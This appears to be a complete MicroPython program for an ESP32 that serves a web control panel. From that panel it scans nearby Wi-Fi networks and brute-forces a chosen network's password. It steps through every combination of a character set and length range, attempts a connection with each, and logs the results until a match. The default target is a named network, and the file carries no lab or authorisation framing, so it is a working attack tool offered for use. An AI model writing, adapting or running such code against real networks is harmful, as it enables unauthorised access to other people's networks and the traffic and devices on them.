import time
import socket
import network


# --- Control Panel Settings ---
AP_SSID = "ESP32-Control"
AP_PASSWORD = ""          # Leave "" for open AP, or set >= 8 chars for WPA2
PANEL_PASSWORD = "esp32"  # Password required on the web login page
LOG_LIMIT = 80            # Max attempt lines kept in RAM


def brute_force_passwords(characters, min_length, max_length):
    base = len(characters)
    if base == 0:
        return
    for length in range(min_length, max_length + 1):
        indices = [0] * length
        while True:
            yield "".join(characters[i] for i in indices)
            pos = length - 1
            while pos >= 0:
                indices[pos] += 1
                if indices[pos] < base:
                    break
                indices[pos] = 0
                pos -= 1
            if pos < 0:
                break


def reset_sta(wlan):
    try:
        wlan.disconnect()
    except OSError:
        pass
    time.sleep_ms(80)
    try:
        if wlan.status() == network.STAT_CONNECTING:
            wlan.active(False)
            time.sleep_ms(100)
            wlan.active(True)
            time.sleep_ms(100)
    except (OSError, AttributeError):
        pass


def html_escape(text):
    return (
        str(text)
        .replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace('"', "&quot;")
    )


def json_escape(text):
    return (
        str(text)
        .replace("\\", "\\\\")
        .replace('"', '\\"')
        .replace("\n", "\\n")
        .replace("\r", "")
    )


def url_decode(s):
    s = s.replace("+", " ")
    out = bytearray()
    i = 0
    n = len(s)
    while i < n:
        if s[i] == "%" and i + 2 < n:
            try:
                out.append(int(s[i + 1 : i + 3], 16))
                i += 3
                continue
            except ValueError:
                pass
        out.append(ord(s[i]) & 0xFF)
        i += 1
    return out.decode("utf-8", "ignore")


def parse_form(body):
    data = {}
    for pair in body.split("&"):
        if "=" in pair:
            k, v = pair.split("=", 1)
            data[url_decode(k)] = url_decode(v)
    return data


def record_attempt(state, line):
    print(line)
    logs = state["logs"]
    logs.append(line)
    if len(logs) > LOG_LIMIT:
        del logs[0 : len(logs) - LOG_LIMIT]


def setup_ap():
    ap = network.WLAN(network.AP_IF)
    ap.active(True)
    time.sleep_ms(200)
    try:
        if AP_PASSWORD and len(AP_PASSWORD) >= 8:
            ap.config(essid=AP_SSID, password=AP_PASSWORD, authmode=network.AUTH_WPA2_PSK)
        else:
            ap.config(essid=AP_SSID, authmode=network.AUTH_OPEN)
    except Exception as e:
        print("AP config note:", e)
    return ap


def scan_networks(sta):
    ssids = []
    seen = set()
    try:
        results = sta.scan()
        for item in results:
            raw_ssid = item[0]
            try:
                name = raw_ssid.decode("utf-8", "ignore").strip()
            except Exception:
                name = str(raw_ssid)
            if name and name not in seen:
                seen.add(name)
                ssids.append((name, item[3]))
    except OSError as e:
        print("Scan error:", e)
    ssids.sort(key=lambda x: x[1], reverse=True)
    return [x[0] for x in ssids]


def login_page(error_msg=""):
    err_html = f'<p style="color:#b91c1c;">{html_escape(error_msg)}</p>' if error_msg else ""
    return f"""<!DOCTYPE html>
<html>
<head>
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>ESP32 Login</title>
<style>
body{{font-family:sans-serif;background:#f4f1ea;color:#222;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}}
.card{{background:#fff;padding:24px;border-radius:10px;box-shadow:0 4px 16px rgba(0,0,0,.08);width:100%;max-width:340px}}
input,button{{width:100%;padding:10px;margin-top:10px;border-radius:6px;border:1px solid #ccc;font-size:15px;box-sizing:border-box}}
button{{background:#3b2f2f;color:#fff;border:none;cursor:pointer;font-weight:600}}
</style>
</head>
<body>
<div class="card">
<h2>ESP32 Access</h2>
<p>Enter password to continue.</p>
{err_html}
<form method="POST" action="/login">
<input type="password" name="password" placeholder="Password" required autofocus>
<button type="submit">Log In</button>
</form>
</div>
</body>
</html>"""


def dashboard_page(state, scanned_ssids, connected_now):
    options = ['<option value="">-- Select scanned network --</option>']
    for s in scanned_ssids:
        sel = " selected" if s == state["target_ssid"] else ""
        options.append(f'<option value="{html_escape(s)}"{sel}>{html_escape(s)}</option>')
    opts_html = "\n".join(options)

    status_badge = "RUNNING" if state["running"] else "STOPPED"
    conn_badge = "CONNECTED" if connected_now else "DISCONNECTED"
    conn_color = "#15803d" if connected_now else "#991b1b"

    match_html = (
        f'<p id="match_box" style="color:#15803d;font-weight:700;">MATCH: {html_escape(state["matched"])} '
        f'({html_escape(str(state["ifconfig"]))})</p>'
        if state["matched"]
        else '<p id="match_box" style="display:none;color:#15803d;font-weight:700;"></p>'
    )
    initial_log = html_escape("\n".join(state["logs"])) if state["logs"] else "No attempts yet."

    return f"""<!DOCTYPE html>
<html>
<head>
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>ESP32 Wi-Fi Job</title>
<style>
body{{font-family:sans-serif;background:#f4f1ea;color:#222;margin:0;padding:18px}}
.box{{max-width:520px;margin:0 auto;background:#fff;padding:20px;border-radius:10px;box-shadow:0 4px 16px rgba(0,0,0,.08)}}
label{{display:block;margin-top:12px;font-size:13px;font-weight:600}}
input,select,button{{width:100%;padding:9px;margin-top:4px;border-radius:6px;border:1px solid #ccc;font-size:14px;box-sizing:border-box}}
.row{{display:flex;gap:10px}}
.row>div{{flex:1}}
button{{background:#3b2f2f;color:#fff;border:none;cursor:pointer;font-weight:600;margin-top:14px}}
button.testbtn{{background:#1d4ed8}}
button.stop{{background:#991b1b}}
button.sec{{background:#57534e}}
.meta{{background:#f9f8f5;padding:10px;border-radius:6px;margin-top:14px;font-size:13px}}
pre{{background:#1c1917;color:#f5f5f4;padding:10px;border-radius:6px;max-height:240px;overflow-y:auto;font-size:12px;line-height:1.4;white-space:pre-wrap;word-break:break-all}}
</style>
</head>
<body>
<div class="box">
<h2>ESP32 Wi-Fi Job (<span id="status_txt">{status_badge}</span>)</h2>
<div style="font-size:13px;font-weight:700;">Target Link: <span id="conn_txt" style="color:{conn_color};">{conn_badge}</span></div>
{match_html}

<form method="POST" action="/test_now">
<label>Immediate Password Test (runs straight away)</label>
<input type="text" name="test_password" value="{html_escape(state["test_password"])}" placeholder="Type exact password to test now" required>
<button class="testbtn" type="submit">Test Password Now</button>
</form>

<hr style="border:none;border-top:1px solid #e5e7eb;margin:18px 0;">

<form method="POST" action="/start">
<label>Scanned Networks</label>
<select id="ssid_pick" onchange="document.getElementById('ssid_inp').value=this.value">
{opts_html}
</select>

<label>Target SSID</label>
<input id="ssid_inp" type="text" name="ssid" value="{html_escape(state["target_ssid"])}" required>

<label>Characters</label>
<input type="text" name="characters" value="{html_escape(state["characters"])}" required>

<div class="row">
<div>
<label>Min Length</label>
<input type="number" name="min_len" min="1" max="63" value="{state["min_len"]}">
</div>
<div>
<label>Max Length</label>
<input type="number" name="max_len" min="1" max="63" value="{state["max_len"]}">
</div>
<div>
<label>Timeout (s)</label>
<input type="number" name="timeout_s" min="1" max="15" value="{state["timeout_s"]}">
</div>
</div>

<button type="submit">Start Range Job</button>
</form>

<form method="POST" action="/scan">
<button class="sec" type="submit">Rescan Wi-Fi</button>
</form>

<form method="POST" action="/stop">
<button class="stop" type="submit">Stop Job</button>
</form>

<div class="meta">
<div id="summary_txt">Attempts: {state["attempt"]} | Current: <b>{html_escape(state["current"])}</b> | Last: {state["last_ms"]} ms</div>
<div style="margin-top:6px"><a href="/logout">Lock</a></div>
</div>

<label>Attempt Log (latest {LOG_LIMIT})</label>
<pre id="log_box">{initial_log}</pre>
</div>

<script>
async function pollStatus() {{
  try {{
    const r = await fetch("/status", {{cache: "no-store"}});
    if (!r.ok) return;
    const d = await r.json();
    document.getElementById("status_txt").textContent = d.running ? "RUNNING" : "STOPPED";
    const c = document.getElementById("conn_txt");
    c.textContent = d.connected ? "CONNECTED" : "DISCONNECTED";
    c.style.color = d.connected ? "#15803d" : "#991b1b";
    document.getElementById("summary_txt").innerHTML =
      "Attempts: " + d.attempt + " | Current: <b>" + d.current + "</b> | Last: " + d.last_ms + " ms";
    const m = document.getElementById("match_box");
    if (d.matched) {{
      m.style.display = "block";
      m.textContent = "MATCH: " + d.matched + " (" + d.ifconfig + ")";
    }}
    if (Array.isArray(d.logs) && d.logs.length > 0) {{
      const box = document.getElementById("log_box");
      box.textContent = d.logs.join("\\n");
      box.scrollTop = box.scrollHeight;
    }}
  }} catch (e) {{}}
}}
setInterval(pollStatus, 1000);
</script>
</body>
</html>"""


def http_response(body, status="200 OK", content_type="text/html; charset=utf-8", extra_headers=""):
    payload = body.encode("utf-8") if isinstance(body, str) else body
    hdr = (
        f"HTTP/1.1 {status}\r\n"
        f"Content-Type: {content_type}\r\n"
        f"Content-Length: {len(payload)}\r\n"
        f"Connection: close\r\n"
        f"{extra_headers}\r\n"
    )
    return hdr.encode("utf-8") + payload


def run():
    ap = setup_ap()
    sta = network.WLAN(network.STA_IF)
    sta.active(True)
    time.sleep_ms(250)

    ip = ap.ifconfig()[0]
    print("AP active:", AP_SSID, "-> http://" + ip)

    scanned_ssids = scan_networks(sta)
    auth_token = "ok_" + str(time.ticks_ms())

    state = {
        "running": False,
        "target_ssid": scanned_ssids[0] if scanned_ssids else "MOLDTELECOM_A90",
        "test_password": "",
        "characters": "abcdefghijklmnopqrstuvwxyz0123456789",
        "min_len": 5,
        "max_len": 8,
        "timeout_s": 3,
        "attempt": 0,
        "current": "",
        "last_ms": 0,
        "matched": None,
        "ifconfig": None,
        "logs": [],
        "queue": [],
        "gen": None,
        "stage": "idle",
        "deadline": 0,
        "t0": 0,
    }

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", 80))
    srv.listen(4)
    srv.settimeout(0.05)

    while True:
        try:
            conn, _ = srv.accept()
            conn.settimeout(1.0)
            try:
                req = conn.recv(2048).decode("utf-8", "ignore")
                if req:
                    lines = req.split("\r\n")
                    parts = lines[0].split(" ")
                    method = parts[0] if len(parts) > 0 else "GET"
                    path = parts[1] if len(parts) > 1 else "/"

                    cookie_val = ""
                    for ln in lines[1:]:
                        if ln.lower().startswith("cookie:"):
                            for c in ln[7:].split(";"):
                                c = c.strip()
                                if c.startswith("esp32_auth="):
                                    cookie_val = c.split("=", 1)[1]

                    body = ""
                    if "\r\n\r\n" in req:
                        body = req.split("\r\n\r\n", 1)[1]

                    is_authed = (cookie_val == auth_token)

                    if path == "/login" and method == "POST":
                        form = parse_form(body)
                        if form.get("password", "") == PANEL_PASSWORD:
                            conn.sendall(
                                http_response(
                                    "",
                                    status="302 Found",
                                    extra_headers=f"Location: /\r\nSet-Cookie: esp32_auth={auth_token}; Path=/; HttpOnly\r\n",
                                )
                            )
                        else:
                            conn.sendall(http_response(login_page("Wrong password.")))

                    elif path == "/logout":
                        conn.sendall(
                            http_response(
                                "",
                                status="302 Found",
                                extra_headers="Location: /\r\nSet-Cookie: esp32_auth=; Path=/; Max-Age=0\r\n",
                            )
                        )

                    elif not is_authed:
                        conn.sendall(http_response(login_page()))

                    else:
                        if path == "/scan" and method == "POST":
                            scanned_ssids = scan_networks(sta)
                            conn.sendall(http_response("", status="302 Found", extra_headers="Location: /\r\n"))

                        elif path == "/stop" and method == "POST":
                            state["running"] = False
                            state["stage"] = "idle"
                            state["queue"] = []
                            reset_sta(sta)
                            conn.sendall(http_response("", status="302 Found", extra_headers="Location: /\r\n"))

                        elif path == "/test_now" and method == "POST":
                            form = parse_form(body)
                            pwd = form.get("test_password", "")
                            state["test_password"] = pwd
                            state["attempt"] = 0
                            state["current"] = ""
                            state["matched"] = None
                            state["ifconfig"] = None
                            state["logs"] = []
                            state["queue"] = [pwd]
                            state["gen"] = None
                            state["running"] = bool(state["target_ssid"]) and len(pwd) > 0
                            state["stage"] = "starting" if state["running"] else "idle"
                            conn.sendall(http_response("", status="302 Found", extra_headers="Location: /\r\n"))

                        elif path == "/start" and method == "POST":
                            form = parse_form(body)
                            state["target_ssid"] = form.get("ssid", state["target_ssid"]).strip()
                            chars = form.get("characters", state["characters"])
                            if chars:
                                state["characters"] = chars
                            try:
                                state["min_len"] = max(1, int(form.get("min_len", state["min_len"])))
                                state["max_len"] = max(state["min_len"], int(form.get("max_len", state["max_len"])))
                                state["timeout_s"] = max(1, int(form.get("timeout_s", state["timeout_s"])))
                            except ValueError:
                                pass

                            state["attempt"] = 0
                            state["current"] = ""
                            state["matched"] = None
                            state["ifconfig"] = None
                            state["logs"] = []
                            state["queue"] = []
                            state["gen"] = brute_force_passwords(
                                state["characters"], state["min_len"], state["max_len"]
                            )
                            state["running"] = bool(state["target_ssid"])
                            state["stage"] = "starting" if state["running"] else "idle"
                            conn.sendall(http_response("", status="302 Found", extra_headers="Location: /\r\n"))

                        elif path == "/status":
                            conn_now = sta.isconnected()
                            logs_json = "[" + ",".join(f'"{json_escape(x)}"' for x in state["logs"]) + "]"
                            matched_json = f'"{json_escape(state["matched"])}"' if state["matched"] else "null"
                            ifcfg_json = f'"{json_escape(state["ifconfig"])}"' if state["ifconfig"] else "null"
                            payload = (
                                f'{{"running":{str(state["running"]).lower()},'
                                f'"connected":{str(conn_now).lower()},'
                                f'"attempt":{state["attempt"]},'
                                f'"current":"{json_escape(state["current"])}",'
                                f'"last_ms":{state["last_ms"]},'
                                f'"matched":{matched_json},'
                                f'"ifconfig":{ifcfg_json},'
                                f'"logs":{logs_json}}}'
                            )
                            conn.sendall(http_response(payload, content_type="application/json"))

                        else:
                            conn.sendall(http_response(dashboard_page(state, scanned_ssids, sta.isconnected())))
            finally:
                try:
                    conn.close()
                except OSError:
                    pass
        except OSError:
            pass

        if state["running"]:
            if state["stage"] == "starting":
                pwd = None
                if state["queue"]:
                    pwd = state["queue"].pop(0)
                elif state["gen"] is not None:
                    try:
                        pwd = next(state["gen"])
                    except StopIteration:
                        pwd = None

                if pwd is None:
                    state["running"] = False
                    state["stage"] = "idle"
                    record_attempt(state, f"Done: finished all {state['attempt']} attempts.")
                    continue

                state["attempt"] += 1
                state["current"] = pwd
                state["t0"] = time.ticks_ms()
                reset_sta(sta)
                try:
                    sta.connect(state["target_ssid"], pwd)
                    state["deadline"] = time.ticks_add(time.ticks_ms(), state["timeout_s"] * 1000)
                    state["stage"] = "waiting"
                except OSError as e:
                    state["last_ms"] = time.ticks_diff(time.ticks_ms(), state["t0"])
                    record_attempt(state, f"#{state['attempt']} {pwd} -> OSError ({state['last_ms']} ms): {e}")
                    reset_sta(sta)
                    state["stage"] = "starting"

            elif state["stage"] == "waiting":
                if sta.isconnected():
                    state["last_ms"] = time.ticks_diff(time.ticks_ms(), state["t0"])
                    state["matched"] = state["current"]
                    state["ifconfig"] = sta.ifconfig()
                    state["running"] = False
                    state["stage"] = "idle"
                    record_attempt(state, f"#{state['attempt']} {state['current']} -> CONNECTED / MATCH ({state['last_ms']} ms)")
                elif time.ticks_diff(state["deadline"], time.ticks_ms()) <= 0:
                    state["last_ms"] = time.ticks_diff(time.ticks_ms(), state["t0"])
                    record_attempt(state, f"#{state['attempt']} {state['current']} -> fail ({state['last_ms']} ms)")
                    reset_sta(sta)
                    state["stage"] = "starting"


run()